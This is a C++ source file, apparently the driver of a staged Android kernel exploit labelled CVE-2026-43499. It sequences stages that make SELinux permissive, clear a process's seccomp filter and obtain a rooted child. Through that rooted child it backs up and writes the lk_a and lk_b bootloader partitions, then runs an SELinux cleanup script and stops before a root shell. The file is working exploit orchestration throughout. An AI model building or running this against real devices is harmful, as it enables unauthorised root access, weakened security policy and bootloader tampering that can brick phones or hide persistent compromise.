/*
 * ZeroWipe 3.0 — staged GhostLock runner.
 *
 * Derived from Haoyu-UT/sesame-root commit fb3b44648ca9bb56b7519f74124549dd53180a
 * (Apache-2.0). This adapter replaces the upstream single-run main with a
 * line protocol that lets the app run the fixed stage order and enforce one
 * timeout per stage:
 *
 *   stdin : STAGE prepare | seccomp | trigger | write | shell | proof | QUIT
 *   stdout: READY / OK <stage> / ERR <stage> <one-line reason>
 *
 * Logs go to stderr. The upstream shell stage needs a root manager, which this
 * port never includes; the "shell" entry point therefore runs only the SELinux
 * cleanup script, retires the rooted child, and reports a plain stop before
 * the root shell. "proof" exists as an entry point but is never reached.
 */

#include "common.h"

#include "attack/bootloader_backup.hpp"
#include "attack/bootloader_write.hpp"
#include "attack/cleanup_verdict.hpp"
#include "attack/ops.hpp"
#include "profile/entry.h"
#include "route/component_catalog.hpp"
#include "route/route_policy.hpp"
#include "session/backend/cve_2026_43499_backend.hpp"
#include "session/exploit_session.hpp"
#include "support/fatal_error.hpp"
#include "support/run_state.hpp"

#include <array>
#include <cerrno>
#include <cstdarg>
#include <cstdio>
#include <cstring>
#include <string>
#include <string_view>

#include <fcntl.h>
#include <poll.h>
#include <signal.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <unistd.h>

using namespace ghostlock;

namespace {
    int g_proto_fd = -1;
    bool g_prepared = false;
    profile::kernel_offsets g_decoded{};
    std::array<char, 256> g_release{};
    profile_entry::component_ids g_ids{};
    runtime::MiddlewareKind g_middleware = runtime::MiddlewareKind::Auto;
    session::VictimChain g_chain{};

    void proto(const char *fmt, ...) {
        if (g_proto_fd < 0) return;
        char buf[1024];
        va_list args;
        va_start(args, fmt);
        const int n = vsnprintf(buf, sizeof(buf), fmt, args);
        va_end(args);
        if (n <= 0) return;
        const size_t len = static_cast<size_t>(n) < sizeof(buf) ? static_cast<size_t>(n)
                                                               : sizeof(buf) - 1;
        ssize_t ignored = write(g_proto_fd, buf, len);
        (void) ignored;
    }

    std::string one_line(std::string text) {
        for (char &c: text) {
            if (c == '\n' || c == '\r' || c == '\t') c = ' ';
        }
        while (!text.empty() && text.back() == ' ') text.pop_back();
        if (text.size() > 760) text.resize(760);
        return text;
    }

    bool route_selection(runtime::MiddlewareKind middleware) {
        const runtime::ComponentSelection selection{
                runtime::FrontendKind::RootChild,
                runtime::BackendKind::Cve2026_43499,
                middleware,
        };
        return runtime::combination_supported(selection);
    }

    session::StageResult dispatch_prepare(const char *debug_dir) {
        auto &s = session::g_exploit_session;
        switch (g_middleware) {
            case runtime::MiddlewareKind::SelectStack:
                return session::backend::Cve2026_43499Policy::prepare_stage<
                        route::SelectPolicy>(s, g_decoded, debug_dir);
            case runtime::MiddlewareKind::TcpZerocopy:
                return session::backend::Cve2026_43499Policy::prepare_stage<
                        route::TcpPolicy>(s, g_decoded, debug_dir);
            case runtime::MiddlewareKind::MulticastWaiter:
                return session::backend::Cve2026_43499Policy::prepare_stage<
                        route::MulticastPolicy>(s, g_decoded, debug_dir);
            case runtime::MiddlewareKind::Sigreturn:
                return session::backend::Cve2026_43499Policy::prepare_stage<
                        route::SigreturnPolicy>(s, g_decoded, debug_dir);
            default:
                return session::StageResult::Failed;
        }
    }

    session::StageResult dispatch_trigger() {
        auto &s = session::g_exploit_session;
        switch (g_middleware) {
            case runtime::MiddlewareKind::SelectStack:
                return session::backend::Cve2026_43499Policy::trigger_stage<
                        route::SelectPolicy>(s);
            case runtime::MiddlewareKind::TcpZerocopy:
                return session::backend::Cve2026_43499Policy::trigger_stage<
                        route::TcpPolicy>(s);
            case runtime::MiddlewareKind::MulticastWaiter:
                return session::backend::Cve2026_43499Policy::trigger_stage<
                        route::MulticastPolicy>(s);
            case runtime::MiddlewareKind::Sigreturn:
                return session::backend::Cve2026_43499Policy::trigger_stage<
                        route::SigreturnPolicy>(s);
            default:
                return session::StageResult::Failed;
        }
    }

    session::StageResult dispatch_write() {
        auto &s = session::g_exploit_session;
        switch (g_middleware) {
            case runtime::MiddlewareKind::SelectStack:
                return session::backend::Cve2026_43499Policy::write_stage<
                        route::SelectPolicy>(s, g_chain);
            case runtime::MiddlewareKind::TcpZerocopy:
                return session::backend::Cve2026_43499Policy::write_stage<
                        route::TcpPolicy>(s, g_chain);
            case runtime::MiddlewareKind::MulticastWaiter:
                return session::backend::Cve2026_43499Policy::write_stage<
                        route::MulticastPolicy>(s, g_chain);
            case runtime::MiddlewareKind::Sigreturn:
                return session::backend::Cve2026_43499Policy::write_stage<
                        route::SigreturnPolicy>(s, g_chain);
            default:
                return session::StageResult::Failed;
        }
    }

    std::string read_file_text(const std::string &path, size_t cap = 65536) {
        support::UniqueFd fd(open(path.c_str(), O_RDONLY | O_CLOEXEC));
        if (!fd.valid()) return {};
        std::string out;
        char buf[4096];
        while (out.size() < cap) {
            const ssize_t got = read(fd.get(), buf, sizeof(buf));
            if (got <= 0) break;
            out.append(buf, static_cast<size_t>(got));
        }
        if (out.size() > cap) out.resize(cap);
        return out;
    }

    constexpr int kBackupReplyWaitMs = 8000;
    constexpr int kWriteReplyWaitMs = 30000;

    void log_backup_result(const attack::bootloader_backup::Result &r) {
        pr_info("bootloader backup: reply lk_a status=%s errno=%u bytes=%llu "
                "lk_b status=%s errno=%u bytes=%llu\n",
                attack::bootloader_backup::status_name(r.status[0]), r.error[0],
                static_cast<unsigned long long>(r.bytes[0]),
                attack::bootloader_backup::status_name(r.status[1]), r.error[1],
                static_cast<unsigned long long>(r.bytes[1]));
    }

    /* Ask the rooted child to read lk_a and lk_b before the cleanup script
     * runs. The cleanup step always runs after this call, whether the backup
     * worked or not; only the same shell stage handles both. */
    void run_bootloader_backup(session::victim::VictimContext &pipes, int cmd_fd,
                               bool parked) {
        const auto &cfg = config::runtime_config_snapshot();
        if (cfg.bootloader_backup_dir.empty()) return;
        if (parked || cmd_fd < 0) {
            pr_warning("bootloader backup: no active rooted command pipe; skipped, "
                       "cleanup still runs\n");
            return;
        }
        errno = 0;
        if (write(cmd_fd, "B", 1) != 1) {
            pr_warning("bootloader backup: could not ask the rooted child errno=%d; "
                       "cleanup still runs\n", errno);
            return;
        }
        const int rfd = pipes.uid_read.get();
        if (rfd < 0) {
            pr_warning("bootloader backup: no reply pipe; cleanup still runs\n");
            return;
        }
        struct pollfd pfd{};
        pfd.fd = rfd;
        pfd.events = POLLIN;
        int ready = 0;
        do {
            ready = poll(&pfd, 1, kBackupReplyWaitMs);
        } while (ready < 0 && errno == EINTR);
        if (ready <= 0) {
            pr_warning("bootloader backup: no reply in %d ms; cleanup still runs\n",
                       kBackupReplyWaitMs);
            return;
        }
        attack::bootloader_backup::Result result{};
        size_t got = 0;
        auto *dst = reinterpret_cast<char *>(&result);
        while (got < sizeof(result)) {
            const ssize_t n = read(rfd, dst + got, sizeof(result) - got);
            if (n < 0) {
                if (errno == EINTR) continue;
                break;
            }
            if (n == 0) break;
            got += static_cast<size_t>(n);
        }
        if (got != sizeof(result)) {
            pr_warning("bootloader backup: short reply %zu of %zu bytes; cleanup still runs\n",
                       got, sizeof(result));
            return;
        }
        log_backup_result(result);
    }

    std::string format_write_result(
            const char *reply, const attack::bootloader_write::Result *r) {
        std::string text = "zerowipe-bootloader-write-result 1\n";
        text += "reply=";
        text += reply;
        text += "\n";
        for (int i = 0; i < 2; i++) {
            const char *name = attack::bootloader_write::kPartitions[i];
            const uint32_t status = r != nullptr
                                            ? r->status[i]
                                            : attack::bootloader_write::kNotAttempted;
            const uint32_t error = r != nullptr ? r->error[i] : 0;
            const uint64_t bytes = r != nullptr ? r->bytes[i] : 0;
            const uint32_t wrote = r != nullptr ? r->wrote[i] : 0;
            const uint32_t verified = r != nullptr ? r->verified[i] : 0;
            text += name;
            text += "_status=";
            text += attack::bootloader_write::status_name(status);
            text += "\n";
            text += name;
            text += "_errno=" + std::to_string(error) + "\n";
            text += name;
            text += "_bytes=" + std::to_string(bytes) + "\n";
            text += name;
            text += "_wrote=";
            text += wrote != 0 ? "yes" : "no";
            text += "\n";
            text += name;
            text += "_verified=";
            text += verified != 0 ? "yes" : "no";
            text += "\n";
        }
        return text;
    }

    void write_result_file(const std::string &path, const std::string &text) {
        if (path.empty()) return;
        errno = 0;
        const int fd = open(path.c_str(), O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
        if (fd < 0) {
            pr_warning("bootloader write: result file open failed path=%s errno=%d (%s)\n",
                       path.c_str(), errno, strerror(errno));
            return;
        }
        (void) fchmod(fd, 0644);
        size_t sent = 0;
        while (sent < text.size()) {
            const ssize_t n = write(fd, text.data() + sent, text.size() - sent);
            if (n < 0) {
                if (errno == EINTR) continue;
                pr_warning("bootloader write: result file write failed errno=%d (%s)\n",
                           errno, strerror(errno));
                break;
            }
            if (n == 0) break;
            sent += static_cast<size_t>(n);
        }
        close(fd);
    }

    void log_write_result(const char *reply, const attack::bootloader_write::Result *r) {
        if (r == nullptr) {
            pr_warning("bootloader write: no result reply=%s\n", reply);
            return;
        }
        pr_info("bootloader write: reply=%s lk_a status=%s errno=%u wrote=%u verified=%u "
                "bytes=%llu | lk_b status=%s errno=%u wrote=%u verified=%u bytes=%llu\n",
                reply,
                attack::bootloader_write::status_name(r->status[0]), r->error[0],
                r->wrote[0], r->verified[0],
                static_cast<unsigned long long>(r->bytes[0]),
                attack::bootloader_write::status_name(r->status[1]), r->error[1],
                r->wrote[1], r->verified[1],
                static_cast<unsigned long long>(r->bytes[1]));
    }

    void run_bootloader_write(session::victim::VictimContext &pipes, int cmd_fd,
                              bool parked) {
        const auto &cfg = config::runtime_config_snapshot();
        if (cfg.bootloader_write_dir.empty()) return;
        if (parked || cmd_fd < 0) {
            pr_warning("bootloader write: no active rooted command pipe; skipped, "
                       "cleanup still runs\n");
            write_result_file(cfg.bootloader_write_result_path,
                              format_write_result("skipped", nullptr));
            return;
        }
        errno = 0;
        if (write(cmd_fd, "W", 1) != 1) {
            pr_warning("bootloader write: could not ask the rooted child errno=%d; "
                       "cleanup still runs\n", errno);
            write_result_file(cfg.bootloader_write_result_path,
                              format_write_result("send-failed", nullptr));
            return;
        }
        const int rfd = pipes.uid_read.get();
        if (rfd < 0) {
            pr_warning("bootloader write: no reply pipe; cleanup still runs\n");
            write_result_file(cfg.bootloader_write_result_path,
                              format_write_result("no-pipe", nullptr));
            return;
        }
        struct pollfd pfd{};
        pfd.fd = rfd;
        pfd.events = POLLIN;
        int ready = 0;
        do {
            ready = poll(&pfd, 1, kWriteReplyWaitMs);
        } while (ready < 0 && errno == EINTR);
        if (ready <= 0) {
            pr_warning("bootloader write: no reply in %d ms; cleanup still runs\n",
                       kWriteReplyWaitMs);
            write_result_file(cfg.bootloader_write_result_path,
                              format_write_result("timeout", nullptr));
            return;
        }
        attack::bootloader_write::Result result{};
        size_t got = 0;
        auto *dst = reinterpret_cast<char *>(&result);
        while (got < sizeof(result)) {
            const ssize_t n = read(rfd, dst + got, sizeof(result) - got);
            if (n < 0) {
                if (errno == EINTR) continue;
                break;
            }
            if (n == 0) break;
            got += static_cast<size_t>(n);
        }
        if (got != sizeof(result)) {
            pr_warning("bootloader write: short reply %zu of %zu bytes; cleanup still runs\n",
                       got, sizeof(result));
            write_result_file(cfg.bootloader_write_result_path,
                              format_write_result("short-reply", nullptr));
            return;
        }
        log_write_result("ok", &result);
        write_result_file(cfg.bootloader_write_result_path,
                          format_write_result("ok", &result));
    }

    void kill_parked(session::ExploitSession &s) {
        if (s.parked_victim > 0) {
            (void) kill(-s.parked_victim, SIGKILL);
            (void) waitpid(s.parked_victim, nullptr, WNOHANG);
            s.parked_victim = -1;
        }
        s.parked_victim_cmd.reset();
    }

    /* Stage: run the cleanup script through the rooted child, retire every
     * rooted process, and stop before the upstream root shell.
     *
     * The rooted child now waits for the cleanup worker and exits with the
     * worker's exit code. The native parent waits on that exit status for up to
     * attack::cleanup_verdict::kWaitMs; the script encodes the repair and enforcing
     * result in that code, so the verdict survives SELinux denying the worker's
     * post-restore writes. */
    std::string run_shell_cleanup() {
        auto &s = session::g_exploit_session;
        const auto &cfg = config::runtime_config_snapshot();
        const auto &profile = s.profile;
        usleep(profile.handoff_pre_dispatch_settle_ms() * 1000U);
        attack::timer_mark("write complete");
        support::log_environment("end");

        if (!g_chain.ever_rooted) {
            return "Stopped before the root shell: write did not root a child.";
        }
        if (!g_chain.child_alive && s.victim.child() <= 0 && s.parked_victim <= 0) {
            return "Stopped before the root shell: the rooted child is gone, so "
                   "SELinux cleanup could not run. Reboot the phone now.";
        }
        (void) unlink(cfg.cleanup_result_path.c_str());
        (void) unlink(cfg.cleanup_log_path.c_str());

        session::victim::VictimContext &pipes = s.victim;
        pid_t rooted_pid = -1;
        bool used_parked = false;
        if (g_chain.child_alive && pipes.child() > 0) {
            run_bootloader_write(pipes, pipes.cmd_write.get(), false);
            run_bootloader_backup(pipes, pipes.cmd_write.get(), false);
            errno = 0;
            const ssize_t sent = write(pipes.cmd_write.get(), "G", 1);
            const int send_errno = sent == 1 ? 0 : errno;
            pr_info("cleanup: child=%d sent=%zd errno=%d%s\n", pipes.child(), sent,
                    send_errno, sent == 1 ? "" : " (send failed)");
            rooted_pid = pipes.child();
            pipes.cmd_write.reset();
        } else if (s.parked_victim > 0) {
            run_bootloader_write(pipes, s.parked_victim_cmd.get(), true);
            run_bootloader_backup(pipes, s.parked_victim_cmd.get(), true);
            errno = 0;
            const ssize_t sent = write(s.parked_victim_cmd.get(), "G", 1);
            const int send_errno = sent == 1 ? 0 : errno;
            pr_info("cleanup: parked child=%d sent=%zd errno=%d%s\n", s.parked_victim,
                    sent, send_errno, sent == 1 ? "" : " (send failed)");
            rooted_pid = s.parked_victim;
            used_parked = true;
            s.parked_victim_cmd.reset();
        } else {
            rooted_pid = pipes.child();
        }
        if (rooted_pid <= 0 && s.parked_victim <= 0) {
            return "Stopped before the root shell: no rooted process accepted the "
                   "cleanup command. Reboot the phone now.";
        }
        if (rooted_pid <= 0) {
            rooted_pid = s.parked_victim;
            used_parked = true;
        }

        const uint64_t start_ms = static_cast<uint64_t>(attack::timer_ms());
        int wait_status = 0;
        bool reaped = false;
        bool timed_out = false;
        bool wait_failed = false;
        while (rooted_pid > 0) {
            const pid_t got = waitpid(rooted_pid, &wait_status, WNOHANG);
            if (got == rooted_pid) {
                reaped = true;
                break;
            }
            if (got < 0 && errno != EINTR) {
                wait_failed = true;
                pr_warning("cleanup: waitpid(%d) failed errno=%d\n", rooted_pid, errno);
                break;
            }
            if (static_cast<uint64_t>(attack::timer_ms()) - start_ms >
                attack::cleanup_verdict::kWaitMs) {
                timed_out = true;
                break;
            }
            usleep(50000);
        }
        if (timed_out) {
            pr_warning("cleanup: script did not exit within %llu ms; retiring rooted child\n",
                       static_cast<unsigned long long>(attack::cleanup_verdict::kWaitMs));
        }
        if (rooted_pid > 0 && !reaped) {
            (void) kill(-rooted_pid, SIGKILL);
            for (int attempt = 0; attempt < 40; attempt++) {
                const pid_t got = waitpid(rooted_pid, &wait_status, WNOHANG);
                if (got == rooted_pid) {
                    reaped = true;
                    break;
                }
                if (got < 0 && errno != EINTR) break;
                usleep(50000);
            }
        }
        if (used_parked) {
            s.parked_victim = -1;
            s.parked_victim_cmd.reset();
        } else {
            kill_parked(s);
        }
        if (pipes.child() > 0) {
            if (pipes.child() == rooted_pid) {
                if (reaped) pipes.mark_child_exited();
            }
            (void) pipes.release_child();
        }
        pipes.cmd_write.reset();
        pipes.uid_read.reset();

        const std::string result = read_file_text(cfg.cleanup_result_path);
        const std::string log_text = read_file_text(cfg.cleanup_log_path, 32768);
        const std::string last_line = attack::cleanup_verdict::last_nonempty_line(log_text);
        attack::cleanup_verdict::Status status;
        if (reaped) status = attack::cleanup_verdict::decode_status(wait_status);
        const attack::cleanup_verdict::Report report =
                attack::cleanup_verdict::build_report(result, status);

        pr_info("cleanup: script result=%s uid=%s id=%s pid=%s\n",
                report.cleanup.c_str(), report.uid.c_str(), report.id.c_str(),
                report.pid.c_str());
        pr_info("cleanup: script exit=%d signal=%d name=%s killed=%s verdict=%s "
                "cause=%s post_restore_writes=%s signal_policy=%s\n",
                status.exit_code, status.signal,
                attack::cleanup_verdict::signal_name(status.signal),
                !status.signaled ? "no" : (status.direct_signal ? "supervisor" : "worker"),
                status.valid ? "valid" : "invalid",
                attack::cleanup_verdict::cause_name(status.cause).c_str(),
                status.post_denied ? "denied" : "ok", report.signal_policy.c_str());
        pr_info("cleanup: policy repair cleanup=%s fixup=%s attempts=%s/%s last_error=%s\n",
                report.cleanup.c_str(), report.fixup.c_str(), report.attempts.c_str(),
                report.max_attempts.c_str(), report.last_error.c_str());
        pr_info("cleanup: SELinux enforce before=%s wrote=%s readback=%s confirmed=%s\n",
                report.restore_before.c_str(), report.restore_wrote.c_str(),
                report.restore_readback.c_str(),
                report.restore_ok ? "yes" : "no");
        if (!last_line.empty()) {
            pr_info("cleanup: script last line=%s\n", last_line.c_str());
        }

        (void) wait_failed;
        return attack::cleanup_verdict::shell_message(report, timed_out, last_line);
    }

    bool load_profile_file(const char *path) {
        const int32_t loaded = profile_entry::read_profile_file(
                path, &g_decoded, g_release.data(), g_release.size(), &g_ids);
        if (loaded != 0) {
            pr_error("cannot load profile path=%s\n", path);
            return false;
        }
        g_middleware = static_cast<runtime::MiddlewareKind>(g_decoded.route_kind());
        if (!route_selection(g_middleware)) {
            pr_error("unsupported route selection: %s\n",
                     std::string(runtime::middleware_name(g_middleware)).c_str());
            return false;
        }
        return true;
    }

    /* Returns true when the app should receive OK for this stage. */
    bool run_stage(const std::string &stage, std::string &error) {
        auto &s = session::g_exploit_session;
        if (stage == "prepare") {
            if (g_prepared) {
                error = "prepare already ran";
                return false;
            }
            struct utsname uts{};
            if (uname(&uts) != 0 || g_decoded.uname_r == nullptr ||
                std::string_view(g_decoded.uname_r) != std::string_view(uts.release)) {
                error = "kernel does not match the profile (profile release " +
                        std::string(g_decoded.uname_r ? g_decoded.uname_r : "<missing>") +
                        ", phone " + std::string(uts.release) + ")";
                return false;
            }
            try {
                const session::StageResult r = dispatch_prepare(nullptr);
                if (r == session::StageResult::Failed) {
                    error = s.layout_lost
                                    ? "the carrier layout could not be placed; nothing was planted"
                                    : "prepare failed";
                    return false;
                }
                g_prepared = true;
                return true;
            } catch (const FatalError &) {
                error = s.layout_lost
                                ? "the carrier layout could not be placed; nothing was planted"
                                : "prepare refused: the profile did not match this phone or kernel";
                return false;
            }
        }
        if (!g_prepared) {
            error = "prepare did not succeed";
            return false;
        }
        /* run_setup captures the runtime config; make sure the cleanup path
         * reflects the environment once the config is available. */
        if (stage == "seccomp") {
            try {
                const session::StageResult r =
                        session::backend::Cve2026_43499Policy::seccomp_stage(s);
                if (r == session::StageResult::Failed) {
                    error = "the profile is missing the task seccomp offset";
                    return false;
                }
                return true;
            } catch (const FatalError &) {
                error = "seccomp check failed";
                return false;
            }
        }
        if (stage == "trigger") {
            try {
                const session::StageResult r = dispatch_trigger();
                if (r == session::StageResult::Failed) {
                    error = s.layout_lost
                                    ? "the carrier layout could not be placed; nothing was planted"
                                    : "Write 1 failed: SELinux was not made permissive";
                    return false;
                }
                return true;
            } catch (const FatalError &) {
                error = "trigger failed";
                return false;
            }
        }
        if (stage == "write") {
            try {
                const session::StageResult r = dispatch_write();
                if (r == session::StageResult::Failed) {
                    if (!g_chain.ever_rooted) {
                        error = "Write 2 failed: no rooted child was produced";
                    } else if (!g_chain.seccomp_ok) {
                        error =
                                "Write 3 failed: the child seccomp filter was not cleared";
                    } else {
                        error = "write failed";
                    }
                    return false;
                }
                return true;
            } catch (const FatalError &) {
                error = "write failed";
                return false;
            }
        }
        if (stage == "shell") {
            error = one_line(run_shell_cleanup());
            return false;
        }
        if (stage == "proof") {
            error = "the root shell was not started, so uid=0 is not proven in this build";
            return false;
        }
        error = "unknown stage";
        return false;
    }
} // namespace

int main(int argc, char **argv) {
    g_proto_fd = dup(STDOUT_FILENO);
    if (g_proto_fd < 0) return 1;
    (void) dup2(STDERR_FILENO, STDOUT_FILENO);
    std::setvbuf(stdout, nullptr, _IOLBF, 0);
    std::setvbuf(stderr, nullptr, _IOLBF, 0);
    signal(SIGPIPE, SIG_IGN);
    support::run_state::configure(false);

    const char *profile_path = nullptr;
    for (int i = 1; i < argc; i++) {
        if (std::string_view(argv[i]) == "--zerowipe-run" && i + 1 < argc) {
            profile_path = argv[++i];
        } else {
            pr_error("usage: %s --zerowipe-run <profile.json>\n", argv[0]);
            return 1;
        }
    }
    if (profile_path == nullptr) {
        pr_error("usage: %s --zerowipe-run <profile.json>\n", argv[0]);
        return 1;
    }
    if (!load_profile_file(profile_path)) {
        proto("ERR load profile failed\n");
        return 1;
    }
    proto("READY\n");

    char line[256];
    while (fgets(line, sizeof(line), stdin) != nullptr) {
        size_t n = strlen(line);
        while (n > 0 && (line[n - 1] == '\n' || line[n - 1] == '\r')) line[--n] = '\0';
        const std::string_view command(line);
        if (command == "QUIT") break;
        constexpr std::string_view kStagePrefix = "STAGE ";
        if (command.substr(0, kStagePrefix.size()) != kStagePrefix) {
            proto("ERR protocol unknown command\n");
            continue;
        }
        const std::string stage(command.substr(kStagePrefix.size()));
        std::string error;
        const bool ok = run_stage(stage, error);
        if (ok) {
            proto("OK %s\n", stage.c_str());
        } else {
            proto("ERR %s %s\n", stage.c_str(), one_line(error).c_str());
        }
    }
    close(g_proto_fd);
    return 0;
}
